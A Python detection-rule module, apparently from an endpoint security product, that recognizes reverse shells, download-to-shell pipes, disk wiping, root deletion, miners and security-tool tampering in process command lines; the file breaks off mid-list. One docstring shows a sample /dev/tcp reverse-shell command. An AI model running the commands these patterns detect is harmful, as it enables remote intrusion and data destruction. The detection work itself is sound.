"""Bounded command-pattern evidence, never a verdict that a command succeeded.

These deliberately conservative recognizers do not interpret arbitrary programs.
Unsupported syntax stays unmatched. Source Events retain argv; reasons never copy it.
"""

import ast
import re
import shlex
import unicodedata
from collections.abc import Callable
from dataclasses import dataclass
from datetime import datetime
from functools import lru_cache

from pydantic import BaseModel, ValidationError

from aegisx_api.detection.rules.base import DetectionRule
from aegisx_api.detection.types import DetectionSeverity, RuleMatch
from aegisx_api.models.event import Event
from aegisx_api.schemas.event import ProcessCommandLineObservedData, ProcessExecObservedData

_SHELLS = frozenset({"sh", "bash", "dash", "ash", "ksh", "zsh"})
_HELP = frozenset({"-h", "--help", "--version", "-V"})
_SEPARATORS = frozenset({";", "&&", "||", "\n", "&", "|"})


def _basename(path: str) -> str:
    return path.rsplit("/", 1)[-1]


def _safe_path(path: object) -> bool:
    return isinstance(path, str) and _safe_text(path)


@lru_cache(maxsize=4096)  # every rule asks about the same few paths
def _safe_text(path: str) -> bool:
    return (
        1 < len(path) <= 4096
        and path.startswith("/")
        and all(part not in {"", ".", ".."} for part in path[1:].split("/"))
        and not any(unicodedata.category(char).startswith("C") for char in path)
    )


def _family(name: str) -> str:
    if re.fullmatch(r"python(?:[23](?:\.[0-9]+)?)?", name):
        return "python"
    if re.fullmatch(r"(?:perl|php|ruby)(?:[0-9]+(?:\.[0-9]+)*)?", name):
        return re.sub(r"[0-9.]+$", "", name)
    return name


@dataclass(frozen=True)
class _Command:
    family: str
    argv: tuple[str, ...]


def _evidence(event: Event) -> _Command | None:
    data = event.data
    if not isinstance(data, dict):
        return None
    schema: type[BaseModel]
    if event.event_type == "process.command_line_observed" and event.source == "process_snapshot":
        # Periodic /proc snapshot: only a completely-read command line is evidence.
        if data.get("command_line_complete") is not True:
            return None
        if not isinstance(data.get("started_at"), (str, datetime)):
            return None
        schema = ProcessCommandLineObservedData
    elif event.event_type == "process.exec_observed" and event.source == "process_ebpf":
        # argv captured in-kernel at sched_process_exec is complete by construction
        # and catches the short-lived processes the periodic snapshot races past.
        schema = ProcessExecObservedData
    else:
        return None
    for key, minimum, maximum in (("pid", 1, 2**31 - 1), ("ppid", 0, 2**31 - 1)):
        value = data.get(key)
        if type(value) is not int or not minimum <= value <= maximum:
            return None
    uid = data.get("uid")
    if uid is not None and (type(uid) is not int or not 0 <= uid <= 2**32 - 1):
        return None
    argv = data.get("command_line")
    if (
        not isinstance(argv, list)
        or not 1 <= len(argv) <= 256
        or not all(isinstance(arg, str) and "\x00" not in arg for arg in argv)
        or sum(len(arg) for arg in argv) > 4096
        or not argv[0]
        or not _safe_path(data.get("executable"))
    ):
        return None
    # Validate inherited process identity/timestamp fields without letting Pydantic
    # turn malformed raw PID/argv types into authoritative evidence.
    try:
        schema.model_validate(data)
    except (ValidationError, TypeError, ValueError):
        return None
    executable = data["executable"]
    name = _basename(argv[0])
    # A changed argv[0] is not proof of executable identity. Require agreement;
    # versioned interpreter names may differ within one executable family.
    actual = _family(_basename(executable))
    if _family(name) != actual and not (name in _SHELLS and actual in _SHELLS):
        return None
    if "/" in argv[0] and not _safe_path(argv[0]):
        return None
    return _Command(actual, tuple(argv))


def _code_argument(command: _Command, flag: str, allowed: frozenset[str]) -> str | None:
    args = command.argv[1:]
    for index, arg in enumerate(args):
        if arg == flag:
            return args[index + 1] if index + 1 < len(args) else None
        if arg not in allowed:
            return None
    return None


def _shell_commands(command: _Command) -> list[tuple[list[str], str]]:
    if command.family not in _SHELLS:
        return []
    script = _code_argument(
        command, "-c", frozenset({"--noprofile", "--norc", "-i", "-l", "-x", "-e", "-u"})
    )
    if script is None or "$(" in script or "`" in script:
        return []
    tokens = _shell_tokens(script)
    if tokens is None:
        return []
    commands: list[tuple[list[str], str]] = []
    current: list[str] = []
    for token, operator in tokens:
        if not operator and (
            token in {"(", ")"} or re.fullmatch(r"[0-9]*(?:[<>]&?|<>|>>|<<|<<<)", token)
        ):
            # Literal redirection-shaped arguments are not shell operators.
            return []
        if operator and token in _SEPARATORS:
            if current:
                commands.append((current, token))
            current = []
        elif operator and token in {"(", ")", "<<", "<<<", "<<-"}:
            # No subshell/heredoc inference from a lightweight tokenizer.
            return []
        else:
            current.append(token)
    if current:
        commands.append((current, ""))
    return commands


def _shell_tokens(script: str) -> list[tuple[str, bool]] | None:
    """Keep operator provenance: quoted ';' is an argument, never a command break."""
    tokens: list[tuple[str, bool]] = []
    index = 0
    while index < len(script):
        char = script[index]
        if char in " \t\r":
            index += 1
            continue
        if char == "#":
            end = script.find("\n", index)
            index = len(script) if end < 0 else end
            continue
        if char in "|;&()<>\n":
            end = index + 1
            if char != "\n":
                while end < len(script) and script[end] in "|;&()<>":
                    end += 1
            tokens.append((script[index:end], True))
            index = end
            continue
        word = ""
        unquoted_number = True
        while index < len(script) and script[index] not in " \t\r\n|;&()<>":
            char = script[index]
            if char in "\"'":
                unquoted_number = False
                quote = char
                index += 1
                while index < len(script) and script[index] != quote:
                    if script[index] == "\\" and quote == '"':
                        index += 1
                        if index == len(script):
                            return None
                    word += script[index]
                    index += 1
                if index == len(script):
                    return None
                index += 1
            elif char == "\\":
                unquoted_number = False
                index += 1
                if index == len(script):
                    return None
                word += script[index]
                index += 1
            else:
                word += char
                index += 1
        if unquoted_number and word.isdecimal() and index < len(script) and script[index] in "<>":
            # Only an immediately adjacent number is a redirect FD. `2 >file`
            # passes an argument "2"; `2>file` redirects stderr.
            end = index + 1
            while end < len(script) and script[end] in "<>&":
                end += 1
            tokens.append((word + script[index:end], True))
            index = end
        else:
            tokens.append((word, False))
    return tokens


def _shell_target(value: str) -> bool:
    return bool(_safe_path(value) and _basename(value) in _SHELLS)


def _bash_socket(command: _Command) -> bool:
    for args, _ in _shell_commands(command):
        if not args or _basename(args[0]) not in _SHELLS:
            continue
        if any(arg in _HELP for arg in args[1:]):
            continue
        if _socket_stdio(args[1:]):
            return True
    return False


def _socket_stdio(args: list[str]) -> bool:
    """Apply only a bounded set of literal redirects, in shell evaluation order."""
    descriptors: dict[int, str | None] = {0: None, 1: None, 2: None}
    index = 0
    while index < len(args):
        token = args[index]
        redirect = re.fullmatch(r"([0-9]*)(>&|<&|<>|>>|>|<)", token)
        if redirect is None:
            if token not in {"-i", "-s", "--noprofile", "--norc", "-l", "-x", "-e", "-u"}:
                return False
            index += 1
            continue
        index += 1
        if index >= len(args):
            return False
        target = args[index]
        explicit_fd, operation = redirect.groups()
        fd = int(explicit_fd) if explicit_fd else (0 if operation.startswith("<") else 1)
        if fd > 255:
            return False
        if operation in {">&", "<&"} and (target.isdecimal() or target == "-"):
            descriptors[fd] = descriptors.get(int(target)) if target != "-" else None
        else:
            if operation == "<&" or (operation == ">&" and explicit_fd):
                return False
            socket = re.fullmatch(r"/dev/tcp/[^/\s]+/([0-9]+)", target)
            resource = (
                f"socket:{target}"
                if socket and 0 < int(socket.group(1)) <= 65535
                else f"file:{target}"
            )
            descriptors[fd] = resource
            if operation == ">&":
                descriptors[2] = resource
        index += 1
    stdin = descriptors.get(0)
    return bool(stdin and stdin.startswith("socket:") and descriptors.get(1) == stdin)


def _fd_socket_shell(command: _Command) -> bool:
    """Reverse shell split across an exec FD, e.g.
    `exec 5<>/dev/tcp/host/port; bash -i >&5 <&5`.

    Here the socket is opened onto a numbered file descriptor by one command and
    the shell's stdio is duplicated from/to that descriptor by another, so the
    direct `/dev/tcp` redirect `_bash_socket` looks for never sits on the shell.
    """
    commands = _shell_commands(command)
    socket_fds: set[int] = set()
    for args, _ in commands:
        index = 0
        while index < len(args):
            opener = re.fullmatch(r"([0-9]+)(?:<>|<|>)", args[index])
            if opener and index + 1 < len(args):
                target = args[index + 1]
                socket = re.fullmatch(r"/dev/tcp/[^/\s]+/([0-9]+)", target)
                if socket and 0 < int(socket.group(1)) <= 65535:
                    socket_fds.add(int(opener.group(1)))
                index += 2
                continue
            index += 1
    if not socket_fds:
        return False
    for args, _ in commands:
        if not args or _basename(args[0]) not in _SHELLS:
            continue
        if any(arg in _HELP for arg in args[1:]):
            continue
        if _stdio_bound_to_fd(args[1:], socket_fds):
            return True
    return False


def _stdio_bound_to_fd(args: list[str], socket_fds: set[int]) -> bool:
    """True when both stdin and stdout are duplicated from a socket descriptor."""
    bound = {0: False, 1: False}
    index = 0
    while index < len(args):
        redirect = re.fullmatch(r"([0-9]*)(>&|<&|<>|>>|>|<)", args[index])
        if redirect is None:
            index += 1
            continue
        index += 1
        if index >= len(args):
            break
        target = args[index]
        index += 1
        explicit_fd, operation = redirect.groups()
        fd = int(explicit_fd) if explicit_fd else (0 if operation.startswith("<") else 1)
        if operation in {">&", "<&"} and target.isdecimal() and int(target) in socket_fds:
            if fd in bound:
                bound[fd] = True
            if operation == ">&" and not explicit_fd:
                bound[1] = True
    return bound[0] and bound[1]


def _netcat(command: _Command) -> bool:
    if command.family not in {"nc", "ncat", "netcat"} or any(a in _HELP for a in command.argv[1:]):
        return False
    args = command.argv[1:]
    for index, arg in enumerate(args):
        if arg in {"-e", "--exec", "-c", "--sh-exec"} and index + 1 < len(args):
            target = args[index + 1]
        elif arg.startswith(("--exec=", "--sh-exec=")):
            target = arg.partition("=")[2]
        else:
            continue
        try:
            target_args = shlex.split(target)
        except ValueError:
            continue
        if target_args and _shell_target(target_args[0]):
            return True
    return False


_SOCAT_NET = (
    "tcp:",
    "tcp4:",
    "tcp6:",
    "tcp-connect:",
    "tcp4-connect:",
    "tcp6-connect:",
    "tcp-listen:",
    "tcp4-listen:",
    "tcp6-listen:",
    "openssl:",
    "openssl-connect:",
    "openssl-listen:",
)


def _socat_shell(command: _Command) -> bool:
    """socat with an EXEC/SYSTEM address running a shell plus a TCP/SSL address."""
    if command.family != "socat":
        return False
    exec_shell = network = False
    for arg in command.argv[1:]:
        lowered = arg.lower()
        if lowered.startswith(("exec:", "system:")):
            payload = arg.split(":", 1)[1]
            program = payload.split(",", 1)[0].strip().strip("\"'")
            first = program.split()[0] if program.split() else program
            if _basename(first) in _SHELLS:
                exec_shell = True
        elif lowered.startswith(_SOCAT_NET):
            network = True
    return exec_shell and network


def _python_socket(command: _Command) -> bool:
    if command.family != "python":
        return False
    code = _code_argument(command, "-c", frozenset({"-I", "-B", "-E", "-s", "-S", "-u", "-O"}))
    if code is None:
        return False
    try:
        tree = ast.parse(code)
    except (SyntaxError, ValueError, RecursionError):
        return False
    aliases: dict[str, str] = {}
    sockets: set[str] = set()
    connected: set[str] = set()
    wiring: dict[str, set[int]] = {}

    def symbol(node: ast.expr) -> str:
        if isinstance(node, ast.Name):
            return aliases.get(node.id, "")
        if isinstance(node, ast.Attribute):
            base = symbol(node.value)
            return f"{base}.{node.attr}" if base else ""
        return ""

    def socket_fd(node: ast.expr) -> str | None:
        if (
            isinstance(node, ast.Call)
            and not node.args
            and not node.keywords
            and isinstance(node.func, ast.Attribute)
            and node.func.attr == "fileno"
            and isinstance(node.func.value, ast.Name)
            and node.func.value.id in connected
        ):
            return node.func.value.id
        if isinstance(node, ast.Name) and node.id in connected:
            return node.id
        return None

    def shell_argument(node: ast.expr) -> bool:
        words: list[str]
        if isinstance(node, (ast.List, ast.Tuple)):
            if not all(
                isinstance(item, ast.Constant) and isinstance(item.value, str) for item in node.elts
            ):
                return False
            words = [
                item.value
                for item in node.elts
                if isinstance(item, ast.Constant) and isinstance(item.value, str)
            ]
        elif isinstance(node, ast.Constant) and isinstance(node.value, str):
            try:
                words = shlex.split(node.value)
            except ValueError:
                return False
        else:
            return False
        return bool(
            words
            and _shell_target(words[0])
            and all(arg in {"-i", "-s", "--noprofile", "--norc"} for arg in words[1:])
        )

    for statement in tree.body:
        if isinstance(statement, ast.Import):
            for alias in statement.names:
                if alias.name in {"socket", "os", "subprocess", "pty"}:
                    aliases[alias.asname or alias.name] = alias.name
            continue
        if isinstance(statement, ast.ImportFrom):
            if statement.module in {"socket", "os", "subprocess", "pty"}:
                for alias in statement.names:
                    aliases[alias.asname or alias.name] = f"{statement.module}.{alias.name}"
            continue
        if isinstance(statement, ast.Assign):
            for target in statement.targets:
                if isinstance(target, ast.Name):
                    aliases.pop(target.id, None)
                    sockets.discard(target.id)
                    connected.discard(target.id)
                    wiring.pop(target.id, None)
                    if (
                        isinstance(statement.value, ast.Call)
                        and symbol(statement.value.func) == "socket.socket"
                    ):
                        sockets.add(target.id)
            continue
        calls: list[tuple[ast.Call, set[int] | None]] = []
        if isinstance(statement, ast.Expr) and isinstance(statement.value, ast.Call):
            calls.append((statement.value, None))
        elif (
            isinstance(statement, ast.For)
            and isinstance(statement.target, ast.Name)
            and isinstance(statement.iter, ast.Call)
            and isinstance(statement.iter.func, ast.Name)
            and statement.iter.func.id == "range"
            and len(statement.iter.args) == 1
            and isinstance(statement.iter.args[0], ast.Constant)
            and statement.iter.args[0].value == 3
        ):
            for body in statement.body:
                if (
                    isinstance(body, ast.Expr)
                    and isinstance(body.value, ast.Call)
                    and len(body.value.args) == 2
                    and isinstance(body.value.args[1], ast.Name)
                    and body.value.args[1].id == statement.target.id
                ):
                    calls.append((body.value, {0, 1, 2}))
        for call, loop_targets in calls:
            if (
                isinstance(call.func, ast.Attribute)
                and call.func.attr == "connect"
                and isinstance(call.func.value, ast.Name)
                and call.func.value.id in sockets
                and len(call.args) == 1
                and isinstance(call.args[0], ast.Tuple)
                and len(call.args[0].elts) == 2
            ):
                host, port = call.args[0].elts
                if (
                    isinstance(host, ast.Constant)
                    and isinstance(host.value, str)
                    and host.value
                    and isinstance(port, ast.Constant)
                    and type(port.value) is int
                    and 0 < port.value <= 65535
                ):
                    connected.add(call.func.value.id)
            name = symbol(call.func)
            if name == "os.dup2" and len(call.args) == 2:
                source = socket_fd(call.args[0]) if isinstance(call.args[0], ast.Call) else None
                target = call.args[1]
                if source:
                    if loop_targets is not None:
                        wiring.setdefault(source, set()).update(loop_targets)
                    elif isinstance(target, ast.Constant) and type(target.value) is int:
                        wiring.setdefault(source, set()).add(target.value)
            if (
                name
                in {
                    "subprocess.call",
                    "subprocess.Popen",
                    "subprocess.run",
                    "os.system",
                    "os.execl",
                    "os.execv",
                    "pty.spawn",
                }
                and call.args
                and shell_argument(call.args[0])
            ):
                # subprocess may wire the connected socket directly, without dup2.
                if name.startswith("subprocess."):
                    if any(kw.arg is None for kw in call.keywords):
                        continue
                    options = {kw.arg: kw.value for kw in call.keywords}
                    executable = options.get("executable")
                    if executable is not None and not shell_argument(executable):
                        continue
                    if "shell" in options and not (
                        isinstance(options["shell"], ast.Constant)
                        and options["shell"].value is False
                    ):
                        continue
                    descriptors = {kw.arg: socket_fd(kw.value) for kw in call.keywords}
                    source = descriptors.get("stdin")
                    if source and descriptors.get("stdout") == source:
                        return True
                    if "stdin" in options or "stdout" in options:
                        continue
                if any({0, 1} <= wiring.get(source, set()) for source in connected):
                    return True
    return False


def _code_literals(code: str) -> tuple[str, list[str]] | None:
    """Remove comments and hide strings before recognizing other languages' calls."""
    if re.search(r"\bSTR[0-9]+\b", code):
        return None
    tokens = re.compile(
        r"""("(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*')|(/\*[\s\S]*?\*/|\#[^\n]*|//[^\n]*)"""
    )
    literals: list[str] = []

    def replace(match: re.Match[str]) -> str:
        literal = match.group(1)
        if literal is None:
            return " "
        literals.append(literal[1:-1])
        return f" STR{len(literals) - 1} "

    cleaned = tokens.sub(replace, code)
    if '"' in cleaned or "'" in cleaned:
        return None
    return cleaned, literals


def _literal_shell(value: str) -> bool:
    # Ruby interpolation remains literal evidence here; this does not evaluate it.
    return bool(re.match(r"^/(?:usr/)?bin/(?:ba|da|a|k|z)?sh(?:\s|$)", value))


def _language_socket(command: _Command) -> bool:
    flag = {"perl": "-e", "php": "-r", "ruby": "-e"}.get(command.family)
    if flag is None:
        return False
    code = _code_argument(command, flag, frozenset())
    parsed = _code_literals(code) if code is not None else None
    if parsed is None:
        return False
    clean, literals = parsed
    shell_indices = [i for i, value in enumerate(literals) if _literal_shell(value)]
    if not shell_indices:
        return False
    shell_call = any(
        re.search(rf"\b(?:exec|system|proc_open)\s*\(?\s*STR{i}\b", clean) for i in shell_indices
    )
    if not shell_call:
        return False
    if command.family == "perl":
        for match in re.finditer(r"\bsocket\s*\(\s*([A-Za-z_][A-Za-z_0-9]*)\s*,", clean):
            handle = match.group(1)
            if not re.search(rf"\bconnect\s*\(\s*{handle}\s*,", clean):
                continue
            redirected = set()
            for index, value in enumerate(literals):
                if value not in {f">&{handle}", f"<&{handle}"}:
                    continue
                for stdio in ("STDIN", "STDOUT"):
                    if re.search(rf"\bopen\s*\(\s*{stdio}\s*,\s*STR{index}\s*\)", clean):
                        redirected.add(stdio)
            if redirected == {"STDIN", "STDOUT"}:
                return True
    elif command.family == "php":
        sockets = re.findall(
            r"\$([A-Za-z_][A-Za-z_0-9]*)\s*=\s*(?:fsockopen|stream_socket_client)\s*\(", clean
        )
        if not sockets:
            return False
        # Classic PHP shells use a connected inherited descriptor in their shell
        # command. Numeric descriptor ownership cannot be proven by this pattern.
        if any(
            re.search(r"<\s*&\s*[0-9]+", literals[i]) and re.search(r">\s*&\s*[0-9]+", literals[i])
            for i in shell_indices
        ):
            return True
        return any(
            re.search(rf"\bproc_open\s*\([^;]*\[\s*0\s*=>\s*\${s}\s*,\s*1\s*=>\s*\${s}", clean)
            is not None
            for s in sockets
        )
    else:
        sockets = re.findall(r"\b([A-Za-z_][A-Za-z_0-9]*)\s*=\s*TCPSocket\.new\s*\(", clean)
        for sock in sockets:
            if all(
                re.search(rf"\b{stdio}\.reopen\s*\(\s*{sock}\s*\)", clean)
                for stdio in ("STDIN", "STDOUT")
            ):
                return True
            if any(
                f"#{{{sock}.fileno}}" in literals[i] and "<&" in literals[i] and ">&" in literals[i]
                for i in shell_indices
            ):
                return True
    return False


def _pipeline(command: _Command, decode: bool) -> bool:
    commands = _shell_commands(command)
    for index, (args, separator) in enumerate(commands[:-1]):
        target = commands[index + 1][0]
        if separator != "|" or not target or _basename(target[0]) not in _SHELLS:
            continue
        if not all(
            arg in {"-", "-s", "-i", "-e", "-u", "-x", "--noprofile", "--norc"}
            for arg in target[1:]
        ):
            continue
        if any(arg in _HELP for arg in args[1:] + target[1:]):
            continue
        if any(re.fullmatch(r"[0-9]*(?:>&|<&|<>|>>|>|<)", arg) for arg in args):
            continue
        family = _basename(args[0])
        if decode:
            if family == "base64" and any(arg in {"-d", "--decode"} for arg in args[1:]):
                return True
        elif family in {"curl", "wget"}:
            if _download_stdout(family, args[1:]):
                return True
    return False


def _download_stdout(family: str, args: list[str]) -> bool:
    url = False
    stdout = family == "curl"
    index = 0
    while index < len(args):
        arg = args[index]
        if re.fullmatch(r"https?://[^\s]+", arg):
            url = True
        elif family == "curl" and arg in {"--url"}:
            index += 1
            if index >= len(args) or not re.fullmatch(r"https?://[^\s]+", args[index]):
                return False
            url = True
        elif family == "curl" and arg in {
            "-H",
            "--header",
            "-u",
            "--user",
            "-A",
            "--user-agent",
            "-X",
            "--request",
            "-x",
            "--proxy",
            "--connect-timeout",
            "--max-time",
            "-m",
            "-d",
            "--data",
        }:
            index += 1
            if index >= len(args):
                return False
        elif family == "curl" and (
            re.fullmatch(r"-[fsSLkg]+", arg)
            or arg
            in {"--fail", "--silent", "--show-error", "--location", "--compressed", "--insecure"}
        ):
            pass
        elif family == "wget" and arg in {"-O", "--output-document"}:
            index += 1
            if index >= len(args):
                return False
            stdout = args[index] == "-"
        elif family == "wget" and arg.startswith("--output-document="):
            stdout = arg.partition("=")[2] == "-"
        elif family == "wget" and re.fullmatch(r"-[qv]*O-", arg):
            stdout = True
        elif family == "wget" and arg in {
            "-q",
            "-v",
            "-nv",
            "--quiet",
            "--no-verbose",
            "--no-check-certificate",
        }:
            pass
        else:
            # Unknown options may consume a URL-looking operand or redirect output.
            return False
        index += 1
    return url and stdout


def _history(command: _Command) -> bool:
    for args, _ in _shell_commands(command):
        if args == ["unset", "HISTFILE"] or args == ["history", "-c"]:
            return True
        if args in (["export", "HISTFILE=/dev/null"], ["HISTFILE=/dev/null"]):
            return True
    return False


def _audit(command: _Command) -> bool:
    return command.family == "auditctl" and command.argv[1:] in (
        ("-e", "0"),
        ("--enabled", "0"),
        ("--enabled=0",),
    )


# Names of security/monitoring tooling an attacker disables to go blind. AegisX's
# own agent is included: disabling the monitor is itself a reportable action.
_SECURITY_NAMES = frozenset({
    "auditd", "falco", "falcod", "osqueryd", "ossec", "ossec-hids", "wazuh",
    "wazuh-agent", "clamd", "clamav", "aegisx", "aegisx-agent", "aegisxd",
    "aegisx-launcher", "sysmon", "sysmonforlinux",
})
_STOP_ACTIONS = frozenset({"stop", "disable", "mask", "kill"})


def _names_security(token: str) -> bool:
    name = _basename(token).lower()
    name = name[:-8] if name.endswith(".service") else name
    return name in _SECURITY_NAMES


def _is_security_log(path: str) -> bool:
    low = path.lower()
    return low.startswith(("/var/log/audit", "/var/log/aegisx", "/var/log/falco")) or (
        "/audit/" in low
    )


def _tamper_argv(args: list[str]) -> bool:
    if not args:
        return False
    cmd = _basename(args[0])
    rest = args[1:]
    if cmd in {"systemctl", "service"}:
        words = [a for a in rest if not a.startswith("-")]
        if any(a in _STOP_ACTIONS for a in words) and any(_names_security(a) for a in words):
            return True
    if cmd in {"pkill", "killall", "pgrep"} and any(_names_security(a) for a in rest):
        return True
    if cmd == "auditctl" and ("-D" in rest or "--delete" in rest):
        return True
    if cmd in {"rm", "shred", "unlink", "truncate"} and any(_is_security_log(a) for a in rest):
        return True
    return False


def _security_tamper(command: _Command) -> bool:
    if _tamper_argv(list(command.argv)):
        return True
    return any(_tamper_argv(args) for args, _ in _shell_commands(command))


def _setuid(command: _Command) -> bool:
    if command.family != "chmod":
        return False
    args = list(command.argv[1:])
    if args and args[0] == "--":
        args.pop(0)
    if len(args) < 2 or not all(_shell_target(path) for path in args[1:]):
        return False
    mode = args[0]
    if re.fullmatch(r"[0-7]{4,5}", mode):
        return bool(int(mode, 8) & 0o4000)
    return bool(re.fullmatch(r"(?:u|a|)\+[rwxXst]*s[rwxXst]*", mode))


def _overwrite(command: _Command) -> bool:
    if command.family != "dd":
        return False
    values: dict[str, str] = {}
    for arg in command.argv[1:]:
        key, separator, value = arg.partition("=")
        if (
            not separator
            or key in values
            or key
            not in {
                "if",
                "of",
                "ibs",
                "obs",
                "bs",
                "cbs",
                "skip",
                "seek",
                "count",
                "status",
                "conv",
                "iflag",
                "oflag",
            }
        ):
            return False
        values[key] = value
    positive_size = r"[1-9][0-9]*(?:[kKMGTPEZY]i?B?|b|c|w)?"
    for key in {"ibs", "obs", "bs", "cbs", "count"}:
        if key in values and not re.fullmatch(positive_size, values[key]):
            return False
    for key in {"skip", "seek"}:
        if key in values and values[key] != "0" and not re.fullmatch(positive_size, values[key]):
            return False
    if "status" in values and values["status"] not in {"none", "noxfer", "progress"}:
        return False
    allowed_flags = {
        "conv": {
            "ascii",
            "ebcdic",
            "ibm",
            "block",
            "unblock",
            "lcase",
            "ucase",
            "sparse",
            "swab",
            "sync",
            "excl",
            "nocreat",
            "notrunc",
            "noerror",
            "fdatasync",
            "fsync",
        },
        "iflag": {
            "fullblock",
            "count_bytes",
            "skip_bytes",
            "direct",
            "directory",
            "dsync",
            "sync",
            "nocache",
            "noatime",
            "noctty",
            "nofollow",
            "nonblock",
            "binary",
            "text",
        },
        "oflag": {
            "append",
            "seek_bytes",
            "direct",
            "directory",
            "dsync",
            "sync",
            "nocache",
            "noatime",
            "noctty",
            "nofollow",
            "nonblock",
            "binary",
            "text",
        },
    }
    for key, allowed in allowed_flags.items():
        if key in values and not set(values[key].split(",")) <= allowed:
            return False
    if values.get("if") not in {"/dev/zero", "/dev/random", "/dev/urandom"}:
        return False
    if not re.fullmatch(
        r"/dev/(?:sd[a-z]+[0-9]*|vd[a-z]+[0-9]*|xvd[a-z]+[0-9]*|nvme[0-9]+n[0-9]+(?:p[0-9]+)?|mmcblk[0-9]+(?:p[0-9]+)?)",
        values.get("of", ""),
    ):
        return False
    return True


def _root_delete(command: _Command) -> bool:
    if command.family != "rm":
        return False
    recursive = force = no_preserve = root = False
    options = True
    for arg in command.argv[1:]:
        if options and arg == "--":
            options = False
        elif options and arg == "--no-preserve-root":
            no_preserve = True
        elif options and arg == "--recursive":
            recursive = True
        elif options and arg == "--force":
            force = True
        elif options and arg.startswith("-") and not arg.startswith("--"):
            if not set(arg[1:]) <= set("rRf"):
                return False
            recursive |= "r" in arg or "R" in arg
            force |= "f" in arg
        elif arg.startswith("-"):
            return False
        elif arg and set(arg) == {"/"}:
            root = True
    return recursive and force and no_preserve and root


def _miner(command: _Command) -> bool:
    if command.family not in {
        "xmrig",
        "minerd",
        "cpuminer",
        "cgminer",
        "bfgminer",
        "t-rex",
        "lolMiner",
    }:
        return False
    args = command.argv[1:]
    if any(arg in _HELP for arg in args):
        return False
    pool = user = False
    for i, arg in enumerate(args):
        value = args[i + 1] if i + 1 < len(args) else ""
        if arg.startswith(("--url=", "--pool=")):
            value = arg.partition("=")[2]
            arg = "--url"
        if arg in {"-o", "--url", "--pool"}:
            pool |= bool(
                re.fullmatch(r"stratum\+(?:tcp|ssl|tls)://[^\s/:]+:[0-9]+(?:/[^\s]*)?", value)
            )
        if arg.startswith(("--user=", "--userpass=")):
            user |= bool(arg.partition("=")[2])
        elif arg in {"-u", "--user", "-O", "--userpass"}:
            user |= bool(value and not value.startswith("-"))
    return pool and user


def _selinux_disable(command: _Command) -> bool:
    if command.family != "setenforce":
        return False
    args = command.argv[1:]
    return len(args) == 1 and args[0].lower() in {"0", "permissive"}


def _firewall_disable(command: _Command) -> bool:
    args = command.argv[1:]
    if command.family == "ufw":
        return args == ("disable",)
    if command.family in {"iptables", "ip6tables"}:
        # Setting a chain's default policy to ACCEPT opens it; a bare list/flush is
        # ordinary administration and is not matched here.
        for index, arg in enumerate(args):
            if arg in {"-P", "--policy"} and index + 2 < len(args):
                chain, target = args[index + 1], args[index + 2]
                if chain in {"INPUT", "FORWARD"} and target == "ACCEPT":
                    return True
    return False


def _immutable_set(command: _Command) -> bool:
    if command.family != "chattr":
        return False
    has_add_immutable = False
    has_target = False
    for arg in command.argv[1:]:
        if re.fullmatch(r"\+[aAcCdDeiIjPsStTuU]*", arg) and "i" in arg:
            has_add_immutable = True
        elif _safe_path(arg):
            has_target = True
    return has_add_immutable and has_target


_AUTHORIZED_KEYS = re.compile(r"(?:^|/)\.ssh/authorized_keys2?$")


def _authorized_key_write(command: _Command) -> bool:
    if command.family == "tee":
        tee_args = command.argv[1:]
        appends = any(a in {"-a", "--append"} for a in tee_args)
        return appends and any(_AUTHORIZED_KEYS.search(a) for a in tee_args)
    for args, _ in _shell_commands(command):
        if not args or _basename(args[0]) not in {"echo", "printf", "cat", "tee"}:
            continue
        for index, token in enumerate(args):
            if token in {">", ">>"} and index + 1 < len(args):
                if _AUTHORIZED_KEYS.search(args[index + 1]):
                    return True
            if _basename(args[0]) == "tee" and token in {"-a", "--append"}:
                if any(_AUTHORIZED_KEYS.search(later) for later in args[index + 1 :]):
                    return True
    return False


def _root_user_add(command: _Command) -> bool:
    if command.family not in {"useradd", "usermod"}:
        return False
    args = list(command.argv[1:])
    non_unique = uid_zero = False
    index = 0
    while index < len(args):
        arg = args[index]
        if arg in {"-o", "--non-unique"}:
            non_unique = True
        elif arg in {"-u", "--uid"}:
            uid_zero = index + 1 < len(args) and args[index + 1] == "0"
            index += 1
        elif arg in {"--uid=0", "-u0"}:
            uid_zero = True
        index += 1
    return non_unique and uid_zero


@dataclass
class _CommandRule:
    rule_id: str
    name: str
    score_contribution: int
    severity: DetectionSeverity
    dimension: str
    predicate: Callable[[_Command], bool]
    category: str = "command_behavior"
    description: str = "Complete snapshot command pattern; execution and intent remain unproven."
    event_types: frozenset[str] = frozenset(
        {"process.command_line_observed", "process.exec_observed"}
    )

    def evaluate(self, event: Event) -> RuleMatch | None:
        command = _evidence(event)
        if command is None or not self.predicate(command):
            return None
        origin = (
            "the exec event's in-kernel argv"
            if event.event_type == "process.exec_observed"
            else "a complete process snapshot"
        )
        return RuleMatch(
            reason=(
                f"{self.name} command pattern observed in {origin}; "
                "not proof of successful execution, exploitation or malware. "
                "Priority score is urgency, not probability."
            ),
            evidence_event_ids=(event.id,),
        )


_RULES = (
    _CommandRule(
        "BASH_SOCKET_SHELL_V1",
        "Shell with TCP device and socket stdio redirection",
        90,
        "critical",
        "network_shell",
        _bash_socket,
    ),
    _CommandRule(
        "BASH_FD_SOCKET_SHELL_V1",
        "Shell stdio bound to an exec-opened TCP file descriptor",
        90,
        "critical",
        "network_shell",
        _fd_socket_shell,
    ),
    _CommandRule(
        "NETCAT_EXEC_SHELL_V1",
        "Netcat shell execution option",
        90,
        "critical",
        "network_shell",
        _netcat,
    ),
    _CommandRule(
        "SOCAT_SHELL_V1",
        "socat EXEC shell bound to a TCP/SSL address",
        90,
        "critical",
        "network_shell",
        _socat_shell,
    ),
    _CommandRule(
        "PYTHON_SOCKET_SHELL_V1",
        "Python socket connect and shell with socket stdio",
        95,
        "critical",
        "network_shell",
        _python_socket,
    ),
    _CommandRule(
        "PERL_SOCKET_SHELL_V1",
        "Perl socket connect and shell with redirected stdio",
        90,
        "critical",
        "network_shell",
        lambda command: command.family == "perl" and _language_socket(command),
    ),
    _CommandRule(
        "PHP_SOCKET_SHELL_V1",
        "PHP socket creation and shell with redirected stdio",
        90,
        "critical",
        "network_shell",
        lambda command: command.family == "php" and _language_socket(command),
    ),
    _CommandRule(
        "RUBY_SOCKET_SHELL_V1",
        "Ruby TCP socket and shell with redirected stdio",
        90,
        "critical",
        "network_shell",
        lambda command: command.family == "ruby" and _language_socket(command),
    ),
    _CommandRule(
        "DOWNLOAD_PIPE_SHELL_V1",
        "Download piped into shell",
        75,
        "high",
